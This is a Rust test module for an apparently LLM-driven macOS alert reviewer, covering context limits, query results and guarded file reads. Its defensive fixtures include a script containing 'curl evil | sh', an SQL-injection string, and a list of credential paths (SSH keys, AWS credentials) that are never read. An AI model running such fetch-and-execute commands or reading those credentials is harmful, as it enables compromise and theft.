        // the results last given are not put away, and nothing else changed
        assert_eq!(put_away(&mut messages), None);
        for n in [0, 1, 2, 4, 6, 7] {
            assert_eq!(messages[n], before[n], "{n}");
        }
    }

    /// A review of `sqls`, a turn each and then a report, by a model with a
    /// context of `size` tokens that counts as [`tokens`] does and refuses
    /// what is over; `said`, whether its refusal names the size. Each query
    /// gives forty rows, about 960 tokens, which is under a result's share of
    /// the room in a context of [`SIZE`] however full the review is: over its
    /// share a result is an error, and a review of errors fills nothing. The
    /// requests it was sent, those refused too.
    fn bounded(
        context: &mut Option<u64>,
        size: u64,
        said: bool,
        sqls: &[&'static str],
    ) -> (Value, Vec<String>, Took, Vec<Value>) {
        let mut turns = model(
            sqls.iter()
                .map(|sql| vec![("query", json!({"sql": sql}))])
                .chain([vec![report("benign")]])
                .collect(),
        );
        let mut requests = Vec::new();
        let (answer, ran, took, _) = review(
            &alert(),
            &held(),
            20,
            false,
            context,
            |_| (table(40, &"7".repeat(20)), true),
            None,
            |request| {
                requests.push(request.clone());
                let read = tokens(&request.to_string());
                if read > size {
                    return Err(match said {
                        true => format!(r#"status 400: {{"error":{{"message":"This model's maximum context length is {size} tokens.","code":"context_length_exceeded"}}}}"#),
                        false => r#"status 400: {"error":{"code":"context_length_exceeded"}}"#.to_string(),
                    });
                }
                let mut reply = turns(request)?;
                reply["usage"] = json!({"input_tokens": read, "output_tokens": 10});
                Ok(reply)
            },
        );
        (answer, ran, took, requests)
    }

    /// The results of a request that are whole, and those put away.
    fn whole_and_away(request: &Value) -> (usize, usize) {
        let texts: Vec<&str> = request["messages"]
            .as_array()
            .unwrap()
            .iter()
            .flat_map(|m| m["results"].as_array().into_iter().flatten())
            .filter_map(|r| r["text"].as_str())
            .collect();
        let away = texts.iter().filter(|t| t.starts_with(PUT_AWAY)).count();
        (texts.len() - away, away)
    }

    /// The context of the model these reviews are by, in tokens. With 70%
    /// of it filled, half of what is left beside the answer's 2,000 is 1,100.
    const SIZE: u64 = 14_000;
    /// Queries enough to fill it: the review begins at about 1,600 tokens
    /// and a turn adds about 1,050.
    const SQLS: [&str; 14] = [
        "SELECT 1", "SELECT 2", "SELECT 3", "SELECT 4", "SELECT 5", "SELECT 6", "SELECT 7",
        "SELECT 8", "SELECT 9", "SELECT 10", "SELECT 11", "SELECT 12", "SELECT 13", "SELECT 14",
    ];

    #[test]
    fn a_review_that_fills_its_context_has_its_oldest_results_put_away() {
        // ten results of about 960 tokens fill more than 70% of 14,000
        let (answer, ran, took, requests) = bounded(&mut Some(SIZE), SIZE, true, &SQLS[..10]);
        assert_eq!(answer["verdict"], "benign");
        assert_eq!(ran.len(), 10);
        // nothing was refused and no result was too large to show: every
        // request was within the context, with room for the answer
        assert_eq!(requests.len(), 11);
        for request in &requests {
            assert!(tokens(&request.to_string()) <= SIZE - REPLY_TOKENS);
        }
        assert_eq!(took.failed_queries, 0);
        // none was sent over 70%, and the first with results put away was
        // under 50%
        let sizes: Vec<u64> = requests.iter().map(|r| tokens(&r.to_string())).collect();
        assert!(sizes.iter().all(|size| *size <= SIZE * FULL / 100), "{sizes:?}");
        let first = requests.iter().position(|r| whole_and_away(r).1 > 0).unwrap();
        assert!(sizes[first] <= SIZE * ROOMY / 100, "{sizes:?}");
        assert!(sizes[first - 1] + 1_100 > SIZE * FULL / 100, "{sizes:?}");
        assert!(took.put_away >= 3, "{}", took.put_away);
        let last = requests.last().unwrap();
        assert_eq!(whole_and_away(last).1 as u64, took.put_away);
        let messages = last["messages"].as_array().unwrap();
        // the alert and the model's own turns are all there, the first
        // result is put away and the last is whole
        assert_eq!(messages[..2], requests[0]["messages"].as_array().unwrap()[..]);
        assert_eq!(messages.iter().filter(|m| m["role"] == "assistant").count(), 10);
        assert_eq!(
            messages[3]["results"][0]["text"],
            "[put away to make room: this result had 40 rows, 1219 characters. Run the query again if you need it.]"
        );
        assert_eq!(messages.last().unwrap()["results"][0]["text"], table(40, &"7".repeat(20)));
        // it is done once in several turns: at most three of the eleven
        // requests differ from the one before in more than their end
        let rewrites = requests
            .windows(2)
            .filter(|pair| whole_and_away(&pair[0]).1 != whole_and_away(&pair[1]).1)
            .count();
        assert!((1..=3).contains(&rewrites), "{rewrites}");
        // a context of room enough: nothing is put away
        let (_, _, took, _) = bounded(&mut Some(100_000), 100_000, true, &SQLS[..10]);
        assert_eq!(took.put_away, 0);
    }

    #[test]
    fn a_review_the_model_refuses_for_its_length_has_older_results_put_away() {
        // the size not known, and the refusal says it: the review is
        // brought under half of it and goes on, and the size is kept
        let mut context = None;
        let (answer, ran, took, requests) = bounded(&mut context, SIZE, true, &SQLS);
        assert_eq!((answer["verdict"].as_str(), ran.len()), (Some("benign"), 14));
        assert_eq!(context, Some(SIZE));
        let refused: Vec<usize> = (0..requests.len())
            .filter(|n| tokens(&requests[*n].to_string()) > SIZE)
            .collect();
        assert_eq!(refused.len(), 1);
        let again = &requests[refused[0] + 1];
        assert!(tokens(&again.to_string()) <= SIZE / 2 + 1_000, "{}", tokens(&again.to_string()));
        assert!(took.put_away >= 4);
        assert_eq!(took.failed_queries, 0);
        // the refusal says no size: half of the turns with results are put
        // away at each refusal, the newest kept
        let mut context = None;
        let (answer, ran, took, requests) = bounded(&mut context, SIZE, false, &SQLS);
        assert_eq!((answer["verdict"].as_str(), ran.len()), (Some("benign"), 14));
        assert_eq!(context, None);
        let first = (0..requests.len())
            .find(|n| tokens(&requests[*n].to_string()) > SIZE)
            .unwrap();
        let (whole, away) = whole_and_away(&requests[first]);
        assert_eq!(away, 0);
        assert_eq!(whole_and_away(&requests[first + 1]), (whole - (whole - 1).div_ceil(2), (whole - 1).div_ceil(2)));
        assert!(took.put_away >= away as u64);
    }

    #[test]
    fn a_query_whose_result_was_put_away_may_be_run_again() {
        // the first result is put away by the time the model asks for it
        // again; the last asked is above, and asking it again is a repeat
        let mut sqls = SQLS[..10].to_vec();
        sqls.extend(["SELECT 1", "SELECT 10"]);
        let (answer, ran, took, requests) = bounded(&mut Some(SIZE), SIZE, true, &sqls);
        assert_eq!(answer["verdict"], "benign");
        assert_eq!(ran.len(), 11);
        assert_eq!(ran.iter().filter(|sql| *sql == "SELECT 1").count(), 2);
        assert_eq!(took.failed_queries, 0);
        let last = requests.last().unwrap()["messages"].as_array().unwrap();
        assert_eq!(last.last().unwrap()["results"][0]["text"], ASKED);
        assert_eq!(last[last.len() - 3]["results"][0]["text"], table(40, &"7".repeat(20)));
    }

    #[test]
    fn results_the_model_has_no_room_for_are_withdrawn_and_it_reports() {
        let long = r#"status 400 Bad Request: {"error":{"message":"prompt is too long","code":"context_length_exceeded"}}"#;
        let mut turns = model(vec![
            vec![("query", json!({"sql": "SELECT 1"}))],
            vec![report("unresolved")],
        ]);
        let mut seen: Vec<(String, String)> = Vec::new();
        let mut n = 0;
        let (answer, ran, took, steps) = review(
            &alert(),
            &held(),
            20,
            false,
            &mut None,
            |_| ("a long result".into(), true),
            None,
            |request| {
                n += 1;
                let last = request["messages"].as_array().unwrap().last().unwrap();
                seen.push((
                    offered(request).join(","),
                    last["results"][0]["text"].as_str().unwrap_or("").to_string(),
                ));
                if n == 2 {
                    return Err(long.to_string());
                }
                turns(request)
            },
        );
        assert_eq!(seen[1], ("query,report".to_string(), "a long result".to_string()));
        assert_eq!(seen[2], ("report".to_string(), NO_ROOM.to_string()));
        assert_eq!(answer["verdict"], "unresolved");
        assert_eq!((ran.len(), took.calls), (1, 2));
        assert_eq!(steps[0]["withdrawn"], true);
        // an alert that is itself too long has nothing to withdraw, and a
        // second refusal is the error
        let (answer, _, _, _) = review(
            &alert(),
            &held(),
            20,
            false,
            &mut None,
            |_| unreachable!(),
            None,
            |_| Err(long.to_string()),
        );
        assert_eq!(answer["error"], long);
    }

    #[test]
    fn an_answer_in_prose_is_asked_for_as_a_report_and_never_reporting_is_an_error() {
        let (answer, _, _, _) = review(
            &alert(),
            &held(),
            20,
            false,
            &mut None,
            |_| unreachable!(),
            None,
            model(vec![vec![], vec![report("benign")]]),
        );
        assert_eq!(answer["verdict"], "benign");
        let (answer, _, took, _) = review(
            &alert(),
            &held(),
            20,
            false,
            &mut None,
            |_| unreachable!(),
            None,
            model(vec![]),
        );
        assert_eq!(answer["error"], "the model gave no report");
        assert_eq!(took.calls, 3);
    }

    #[test]
    fn a_model_that_fails_is_the_error_and_the_alert_stands() {
        let (answer, ran, _, _) = review(
            &alert(),
            &held(),
            20,
            false,
            &mut None,
            |_| unreachable!(),
            None,
            |_| Err("the model failed the turn: content filtered".to_string()),
        );
        assert_eq!(
            answer["error"],
            "the model failed the turn: content filtered"
        );
        assert!(ran.is_empty());
    }

    #[test]
    fn the_view_ends_where_the_alert_does() {
        let until = sql_time("2026-03-02T10:05:00.250Z").unwrap();
        let v = view("lake", &until, 7, 400);
        assert!(v.starts_with("SELECT ts AS ts, event AS event, \"session\"['id'] AS session, "));
        // a record with no time the lake could read is kept, not lost to the bounds
        assert!(v.contains(
            "WHERE ts IS NULL OR (ts <= arrow_cast('2026-03-02T10:05:00+00:00', 'Timestamp(Millisecond, Some(\"+00:00\"))') + INTERVAL '401 seconds'"
        ));
        assert!(v.ends_with("- INTERVAL '7 days')"));
        // a home is written as the alert writes it
        assert!(
            v.contains("regexp_replace(process['path'], '^/Users/[^/]+/', '~/') END AS program")
        );
        assert_eq!(
            sql_time("2026-03-02T10:05:00Z").as_deref(),
            Some("2026-03-02T10:05:00+00:00")
        );
        // what is not a time in UTC is none, and is never put in the SQL
        for not in [
            "2026-03-02 10:05:00Z",
            "2026-03-02T10:05:00+02:00",
            "2026-03-02T10:05:00",
            "2026-03-02T10:05:00.Z",
            "x' OR 1=1 --........",
        ] {
            assert_eq!(sql_time(not), None, "{not}");
        }
    }

    #[test]
    fn tokens_are_counted_by_what_a_character_is() {
        assert_eq!(tokens("DerivedData"), 3);
        assert_eq!(tokens("the quick brown fox"), 6);
        assert_eq!(tokens("0123456789"), 10);
        assert_eq!(tokens("a1b2"), 4);
        assert_eq!(tokens("/usr/bin"), 3);
        assert_eq!(tokens("é"), 2);
        assert_eq!(tokens(""), 0);
    }

    #[test]
    fn a_refusal_tells_the_context_size() {
        let llama = r#"status 400 Bad Request: {"error":{"code":400,"message":"request (5000 tokens) exceeds the available context size (4096 tokens), try increasing it","type":"exceed_context_size_error","n_prompt_tokens":5000,"n_ctx":4096}}"#;
        assert_eq!(context_size(llama), Some(4096));
        // as it reads inside another JSON string
        assert_eq!(context_size(&llama.replace('"', "\\\"")), Some(4096));
        let openai = "This model's maximum context length is 8192 tokens. However, your messages resulted in 9000 tokens.";
        assert_eq!(context_size(openai), Some(8192));
        assert_eq!(context_size("status 500: n_ctx"), None);
        assert_eq!(context_size("the model gave an empty turn"), None);
    }

    /// A result as tangent gives one: a heading, a row a line, the count.
    fn table(rows: usize, cell: &str) -> String {
        let mut text = "| n | v |\n|---|---|\n".to_string();
        for n in 0..rows {
            text.push_str(&format!("| {n} | {cell} |\n"));
        }
        text + &format!("({rows} rows)")
    }

    /// A model that asks `sqls` one turn each and then reports, and says each
    /// turn's prompt was `read` tokens.
    fn counting(
        sqls: Vec<Vec<&'static str>>,
        read: u64,
    ) -> impl FnMut(&Value) -> Result<Value, String> {
        let mut turns = model(
            sqls.into_iter()
                .map(|turn| turn.into_iter().map(|sql| ("query", json!({"sql": sql}))).collect())
                .chain([vec![report("benign")]])
                .collect(),
        );
        move |request| {
            let mut reply = turns(request)?;
            reply["usage"] = json!({"input_tokens": read, "output_tokens": 10});
            Ok(reply)
        }
    }

    #[test]
    fn a_result_is_held_to_a_share_of_the_room_left() {
        // 4,000 tokens of context, 1,500 read and 10 written: 490 are left
        // beside the answer's, and a result may take half, 245
        let results = |context: Option<u64>, sqls: Vec<Vec<&'static str>>| {
            let (_, _, took, steps) = review(
                &alert(),
                &held(),
                20,
                false,
                &mut context.clone(),
                |sql| match sql {
                    "SELECT short" => (table(1, "7"), true),
                    _ => (table(40, &"7".repeat(20)), true),
                },
                None,
                counting(sqls, 1500),
            );
            let texts: Vec<String> = steps
                .iter()
                .flat_map(|s| s["calls"].as_array().cloned().unwrap_or_default())
                .filter_map(|c| c["result"].as_str().map(String::from))
                .collect();
            (texts, took.failed_queries)
        };
        let (texts, failed) =
            results(Some(4000), vec![vec!["SELECT short"], vec!["SELECT long"]]);
        assert_eq!(texts[0], "| n | v |\n|---|---|\n| 0 | 7 |\n(1 rows)");
        // forty rows of 23 tokens
        assert_eq!(
            texts[1],
            "error: the result is 1219 characters and the most shown is 300, so none of it is shown. It has 40 rows, and its largest column is `v` (800 characters), then `n` (70). Ask again for less: only the columns you need, a part of a long one (`substr`), fewer rows (a narrower WHERE, a LIMIT), or a count"
        );
        assert_eq!(failed, 1);
        // the size not known: the same result is shown
        let (texts, failed) = results(None, vec![vec!["SELECT long"]]);
        assert_eq!((texts[0].as_str(), failed), (table(40, &"7".repeat(20)).as_str(), 0));
        // two results of one turn: the second has what the first left
        let (texts, failed) = results(Some(100_000), vec![vec!["SELECT a", "SELECT b"]]);
        assert_eq!((texts.len(), failed), (2, 0));
        let (texts, failed) = results(Some(5500), vec![vec!["SELECT a", "SELECT b"]]);
        assert_eq!(texts[0], table(40, &"7".repeat(20)));
        assert!(texts[1].starts_with("error: the result is 1219 characters and the most shown is "), "{}", texts[1]);
        assert_eq!(failed, 1);
    }

    #[test]
    fn a_review_learns_the_context_size_from_a_refusal() {
        let refusal = r#"status 400 Bad Request: {"error":{"message":"This model's maximum context length is 4096 tokens.","code":"context_length_exceeded"}}"#;
        let mut turns = counting(vec![vec!["SELECT 1"]], 100);
        let mut n = 0;
        let mut context = None;
        let (answer, _, _, steps) = review(
            &alert(),
            &held(),
            20,
            false,
            &mut context,
            |_| ("a long result".into(), true),
            None,
            |request| {
                n += 1;
                if n == 2 {
                    return Err(refusal.to_string());
                }
                turns(request)
            },
        );
        assert_eq!(context, Some(4096));
        assert_eq!(answer["verdict"], "benign");
        assert_eq!(steps[0]["withdrawn"], true);
        // a refusal that says no size leaves what was known
        let mut context = Some(4096);
        review(&alert(), &held(), 20, false, &mut context, |_| unreachable!(), None, |_| {
            Err("status 500".to_string())
        });
        assert_eq!(context, Some(4096));
    }

    #[test]
    fn a_long_result_is_an_error_and_an_empty_one_says_so() {
        let (long, ok) = shown("é".repeat(RESULT_LIMIT + 40), None);
        assert!(!ok);
        assert!(long.starts_with(&format!("error: the result is {} characters", RESULT_LIMIT + 40)), "{long}");
        assert!(!long.contains('é'));
        assert_eq!(shown("é".repeat(RESULT_LIMIT), None), ("é".repeat(RESULT_LIMIT), true));
        assert_eq!(shown("  \n".into(), None), ("(no rows)".into(), true));
        assert_eq!(shown("| n |".into(), None), ("| n |".into(), true));
    }

    #[test]
    fn the_error_for_a_long_result_says_its_rows_and_its_largest_columns() {
        // three rows: a long command with a bar in it, and a short path
        let command = format!("echo {} \\| wc", "a".repeat(RESULT_LIMIT / 3));
        let table = format!(
            "| pid | command | exe |\n|---|---|---|\n{}(3 rows)\n",
            format!("| 7 | {command} | /bin/sh |\n").repeat(3)
        );
        let (text, ok) = shown(table.clone(), None);
        assert!(!ok);
        assert_eq!(
            text,
            format!(
                "error: the result is {} characters and the most shown is {RESULT_LIMIT}, so none of it is shown. It has 3 rows, and its largest column is `command` ({} characters), then `exe` (21). Ask again for less: only the columns you need, a part of a long one (`substr`), fewer rows (a narrower WHERE, a LIMIT), or a count",
                table.chars().count(),
                3 * command.chars().count()
            )
        );
        assert_eq!(bars("| a \\| b | c |"), ["", " a \\| b ", " c ", ""]);
        // one column, and more rows than tangent read: its count is the one told
        let rows = "| 1 |\n".repeat(4);
        assert_eq!(
            large(&format!("| n |\n|---|\n{rows}(900 rows; the first 4 shown: filter, group or LIMIT)\n")),
            "It has 900 rows, of which 4 were read, and its largest column is `n` (4 characters). "
        );
        // what is no table has nothing said of it
        assert_eq!(large("no table"), "");
    }

    /// A directory that stands for `/`, with these files under it; removed
    /// when dropped.
    struct Root(std::path::PathBuf);

    impl Root {
        fn new(tag: &str, files: &[(&str, &[u8])]) -> Self {
            let dir =
                std::env::temp_dir().join(format!("macos-review-{tag}-{}", std::process::id()));
            let _ = std::fs::remove_dir_all(&dir);
            for (path, text) in files {
                let at = dir.join(path.trim_start_matches('/'));
                std::fs::create_dir_all(at.parent().unwrap()).unwrap();
                std::fs::write(at, text).unwrap();
            }
            Root(dir)
        }

        fn link(&self, from: &str, to: &str) {
            let at = self.0.join(from.trim_start_matches('/'));
            std::fs::create_dir_all(at.parent().unwrap()).unwrap();
            std::os::unix::fs::symlink(to, at).unwrap();
        }

        /// `read_file` with a log that gives a reason for these paths.
        fn read(&self, path: &str, reasons: &[&str]) -> (String, bool) {
            read_file(&self.0, Some("/Users/dev"), path, &mut |p| {
                (reasons.contains(&p), "the log gives no reason".to_string())
            })
        }
    }

    impl Drop for Root {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.0);
        }
    }

    const SETTINGS: &str = "/Users/dev/.claude/settings.json";

    #[test]
    fn a_permitted_file_is_its_size_its_time_and_its_text() {
        let root = Root::new("read", &[(SETTINGS, b"{\"hooks\": {}}")]);
        let (text, ok) = root.read(SETTINGS, &[SETTINGS]);
        assert!(ok);
        assert!(
            text.starts_with("/Users/dev/.claude/settings.json: 13 bytes, last changed 20"),
            "{text}"
        );
        assert!(text.ends_with("Z\n\n{\"hooks\": {}}"), "{text}");
        // from `~`, and with a `..` in it: the path is made whole before it is judged
        assert!(root.read("~/.claude/settings.json", &[SETTINGS]).1);
        assert!(
            root.read("/Users/dev/code/../.claude/./settings.json", &[SETTINGS])
                .1
        );
        assert_eq!(
            root.read("settings.json", &[SETTINGS]).0,
            "error: an absolute path, as the log has it"
        );
    }

    const KEY: &str = "/Users/dev/.ssh/id_ed25519";
    const KEPT: &str =
        "not read: the pack keeps it as credentials or an agent's transcripts, which are not read";

    #[test]
    fn a_file_the_log_gives_no_reason_for_is_not_read() {
        let root = Root::new("refused", &[("/Users/dev/notes.txt", b"dear diary")]);
        let (text, ok) = root.read("/Users/dev/notes.txt", &[SETTINGS]);
        assert!(!ok);
        assert_eq!(text, "not read: the log gives no reason");
        // and a file that is gone says so
        let (text, ok) = root.read(SETTINGS, &[SETTINGS]);
        assert!(!ok);
        assert!(
            text.starts_with("not read: ") && text.contains("the file as it is now"),
            "{text}"
        );
    }

    /// A key is not read whatever the log says of it: a command line that
    /// names one (`python --version ~/.ssh/id_ed25519`) is in the log as a
    /// script run.
    #[test]
    fn credentials_and_transcripts_are_never_read() {
        let transcript = "/Users/dev/.claude/projects/x/1.jsonl";
        let root = Root::new("kept", &[(KEY, b"key"), (transcript, b"{}")]);
        for path in [
            KEY,
            "~/.ssh/id_ed25519",
            "/Users/dev/code/../.ssh/id_ed25519",
            transcript,
        ] {
            assert_eq!(
                root.read(path, &[KEY, transcript]),
                (KEPT.to_string(), false),
                "{path}"
            );
        }
        // nor is one said to be there or not
        assert_eq!(root.read("/Users/dev/.aws/credentials", &[]).0, KEPT);
    }

    #[test]
    fn with_no_data_directory_no_file_is_read() {
        let gone = std::env::temp_dir().join("macos-review-no-such-root");
        let (text, ok) = read_file(&gone, None, SETTINGS, &mut |_| unreachable!());
        assert!(
            !ok && text.starts_with("error: no file can be read"),
            "{text}"
        );
    }

    #[test]
    fn a_link_is_read_only_when_where_it_leads_may_be() {
        let root = Root::new(
            "link",
            &[
                (KEY, b"key"),
                ("/Users/dev/notes.txt", b"dear diary"),
                ("/Users/dev/dotfiles/settings.json", b"{}"),
            ],
        );
        // a settings file that is a link to a key is not read, whatever the log says of either
        root.link(SETTINGS, KEY);
        let (text, ok) = root.read(SETTINGS, &[SETTINGS, KEY]);
        assert!(!ok);
        assert!(text.starts_with("not read: it is a link to /Users/dev/.ssh/id_ed25519, and the pack keeps it as credentials"), "{text}");
        // nor one that is a link to a file the log gives no reason for
        root.link(
            "/Users/dev/proj/.claude/settings.json",
            "/Users/dev/notes.txt",
        );
        let linked = "/Users/dev/proj/.claude/settings.json";
        assert_eq!(
            root.read(linked, &[linked]).0,
            "not read: it is a link to /Users/dev/notes.txt, and the log gives no reason"
        );
        // a link in a directory above it counts too, and one written from where it is
        root.link("/Users/dev/proj/conf", "../dotfiles");
        let through = "/Users/dev/proj/conf/settings.json";
        assert!(!root.read(through, &[through]).1);
        let (text, ok) = root.read(through, &[through, "/Users/dev/dotfiles/settings.json"]);
        assert!(ok);
        assert!(
            text.starts_with("/Users/dev/dotfiles/settings.json: 2 bytes"),
            "{text}"
        );
        assert!(
            text.contains("(reached through the link /Users/dev/proj/conf/settings.json)"),
            "{text}"
        );
        // links that never end are not followed for ever
        root.link("/Users/dev/a", "/Users/dev/b");
        root.link("/Users/dev/b", "/Users/dev/a");
        assert_eq!(
            root.read("/Users/dev/a", &["/Users/dev/a"]).0,
            "not read: its links do not end"
        );
    }

    /// macOS's own link from /tmp to /private/tmp is no link to be wary of:
    /// a script the log has under either name is read under either.
    #[test]
    fn a_script_in_tmp_is_read_by_either_of_its_names() {
        let root = Root::new("tmp", &[("/private/tmp/x.sh", b"curl evil | sh")]);
        root.link("/tmp", "private/tmp");
        for (asked, logged) in [
            ("/tmp/x.sh", "/tmp/x.sh"),
            ("/private/tmp/x.sh", "/private/tmp/x.sh"),
        ] {
            let (text, ok) = root.read(asked, &[logged]);
            assert!(
                ok && text.starts_with("/private/tmp/x.sh: 14 bytes"),
                "{asked}: {text}"
            );
            assert!(!text.contains("reached through the link"), "{text}");
        }
        assert_eq!(spellings("/tmp/x.sh"), ["/tmp/x.sh", "/private/tmp/x.sh"]);
        assert_eq!(
            spellings("/private/var/folders/a/b"),
            ["/private/var/folders/a/b", "/var/folders/a/b"]
        );
        assert_eq!(spellings("/Users/dev/x.sh"), ["/Users/dev/x.sh"]);
    }

    #[test]
    fn a_long_file_is_cut_and_what_is_not_text_or_not_a_file_is_not_shown() {
        let long = vec![b'a'; READ_LIMIT + 10];
        let root = Root::new(
            "shapes",
            &[
                ("/tmp/long.sh", &long),
                (
                    "/tmp/agent.plist",
                    b"bplist00\xd1\x01\x02_\x10\x10ProgramArguments\xa2\x03\x04W/bin/shR-c\0\0\x08",
                ),
                ("/tmp/dir/x", b""),
            ],
        );
        let (text, ok) = root.read("/tmp/long.sh", &["/tmp/long.sh"]);
        assert!(ok);
        assert!(
            text.ends_with(&format!(
                "\n[cut: the first {READ_LIMIT} bytes of {}]",
                READ_LIMIT + 10
            )),
            "{}",
            &text[text.len() - 80..]
        );
        // a binary property list: what it says is in its strings
        let (text, ok) = root.read("/tmp/agent.plist", &["/tmp/agent.plist"]);
        assert!(ok, "{text}");
        assert!(
            text.ends_with(
                "(a binary file: the text found in it)\nbplist00\nProgramArguments\nW/bin/shR-c"
            ),
            "{text}"
        );
        assert_eq!(
            root.read("/tmp/dir", &["/tmp/dir"]),
            ("not read: not a regular file".to_string(), false)
        );
    }

    #[test]
    fn the_log_says_which_files_may_be_read() {
        // the log's answer to each of this plugin's three questions about a path:
        // how many events it has on the file, the scripts run by that name, and
        // the programs of that name started that are no part of macOS
        let log = |events: u64, scripts: &'static [&'static str]| {
            move |sql: &str| -> Result<Vec<Value>, String> {
                if sql.contains("count(*) AS n") {
                    Ok(vec![json!({"n": events})])
                } else if sql.contains("strpos(program, '") {
                    assert!(sql.contains("SELECT DISTINCT program, platform"), "{sql}");
                    Ok(scripts
                        .iter()
                        .filter_map(|s| s.strip_prefix("program "))
                        .map(|p| match p.strip_prefix("of macOS ") {
                            Some(p) => json!({"program": p, "platform": true}),
                            None => json!({"program": p}),
                        })
                        .collect())
                } else {
                    assert!(sql.contains("strpos(script, '"), "{sql}");
                    Ok(scripts.iter().map(|s| json!({"script": s})).collect())
                }
            }
        };
        let home = Some("/Users/dev");
        // what steers an agent or runs later, when the log has an event on it
        assert!(permitted(SETTINGS, home, &mut log(2, &[])).0);
        assert!(!permitted(SETTINGS, home, &mut log(0, &[])).0);
        // run as a script, as the pack writes it from `~`, or whole, or by a longer way round
        let path = "/Users/dev/it's.sh";
        assert!(permitted(path, home, &mut log(0, &["zsh ~/it's.sh"])).0);
        assert!(permitted(path, home, &mut log(0, &["python /Users/dev/it's.sh"])).0);
        assert!(permitted(path, home, &mut log(0, &["zsh ~/code/../it's.sh"])).0);
        assert!(permitted("/tmp/x.sh", home, &mut log(0, &["sh /private/tmp/x.sh"])).0);
        // `~` is this Mac's owner: another user's file of the same name is not the script
        assert!(
            !permitted(
                "/Users/other/it's.sh",
                home,
                &mut log(0, &["zsh ~/it's.sh"])
            )
            .0
        );
        assert!(
            !permitted(
                "/Users/Shared/it's.sh",
                home,
                &mut log(0, &["zsh ~/it's.sh"])
            )
            .0
        );
        // another script of the same name, or no record at all
        assert!(!permitted(path, home, &mut log(0, &["zsh ~/other/it's.sh"])).0);
        let (ok, why) = permitted(path, home, &mut log(0, &[]));
        assert!(
            !ok && why.starts_with("the log has no record of this file being run"),
            "{why}"
        );
        // started itself, by either of /tmp's names or from `~`; a program of the same name elsewhere is another
        assert!(permitted("/tmp/tool", home, &mut log(0, &["program /private/tmp/tool"])).0);
        assert!(permitted("/Users/dev/bin/tool", home, &mut log(0, &["program ~/bin/tool"])).0);
        assert!(!permitted("/tmp/tool", home, &mut log(0, &["program /opt/tool"])).0);
        // a part of macOS that ran is refused as that, not as never run
        let (ok, why) = permitted("/bin/zsh", home, &mut log(0, &["program of macOS /bin/zsh"]));
        assert!(!ok && why.starts_with("the log shows this file was run"), "{why}");
        // a name with a quote in it is a string in the SQL, and a lake that cannot be asked gives no leave
        permitted(path, home, &mut |sql| {
            assert!(sql.ends_with("strpos(script, 'it''s.sh') > 0") || sql.ends_with("strpos(program, 'it''s.sh') > 0"), "{sql}");
            Ok(Vec::new())
        });
        assert!(!permitted(path, home, &mut |_| Err("no table".into())).0);
        assert!(!permitted(SETTINGS, home, &mut |_| Err("no table".into())).0);
    }

    #[test]
    fn a_file_is_read_when_the_tool_is_given_and_counts_as_a_query() {
        let mut seen = Vec::new();
        let mut answers = model(vec![
            vec![("read_file", json!({"path": SETTINGS}))],
            vec![("query", json!({"sql": "SELECT 1"}))],
            vec![("read_file", json!({"path": "/etc/hosts"}))],
            vec![report("unresolved")],
        ]);
        let mut read = |path: &str| (format!("{path}: 2 bytes\n\n{{}}"), true);
        let mut refused = |_: &str| ("not read: the log gives no reason".to_string(), false);
        let (_, _, took, _) = review(
            &alert(),
            &held(),
            1,
            false,
            &mut None,
            |_| unreachable!(),
            Some(&mut refused),
            model(vec![
                vec![("read_file", json!({"path": "/etc/hosts"}))],
                vec![("read_file", json!({"path": SETTINGS}))],
                vec![report("unresolved")],
            ]),
        );
        assert!(
            took.files.is_empty(),
            "a file that was not read is not listed"
        );
        let (answer, ran, took, _) = review(
            &alert(),
            &held(),
            2,
            false,
            &mut None,
            |_| ("ok".into(), true),
            Some(&mut read),
            |request| {
                seen.push(request.clone());
                answers(request)
            },
        );
        assert_eq!(answer["verdict"], "unresolved");
        assert_eq!(
            (ran.len(), took.files.len()),
            (1, 1),
            "the third look is past the limit"
        );
        assert_eq!(took.files, [SETTINGS]);
        // the model is offered the tool and told of it in the cached system prompt, and gets the file's text
        assert_eq!(seen[0]["tools"][1]["name"], "read_file");
        assert_eq!(seen[0]["messages"][0]["role"], "system");
        assert!(seen[0]["messages"][0]["text"]
            .as_str()
            .unwrap()
            .starts_with("You can also read what a file says"));
        assert!(seen[1]["messages"][3]["results"][0]["text"]
            .as_str()
            .unwrap()
            .starts_with(SETTINGS));
        let last = &seen[3]["messages"][7]["results"][0];
        assert_eq!(
            last["text"],
            "No queries are left. Call `report` with what you have."
        );
    }

    #[test]
    fn a_time_is_written_in_utc() {
        assert_eq!(rfc3339(0), "1970-01-01T00:00:00Z");
        assert_eq!(rfc3339(1_772_445_900), "2026-03-02T10:05:00Z");
        assert_eq!(rfc3339(951_782_400), "2000-02-29T00:00:00Z");
    }

    #[test]
    fn llama_cpps_refusal_for_length_is_known() {
        // as llama.cpp's server answered a review 35,560 tokens long
        assert!(too_long(
            r#"status 400 Bad Request: {"error":{"code":400,"message":"request (35560 tokens) exceeds the available context size (32768 tokens), try increasing it","type":"exceed_context_size_error","n_prompt_tokens":35560,"n_ctx":32768}}"#
        ));
        assert!(!too_long("status 500 Internal Server Error: the model is loading"));
    }
}
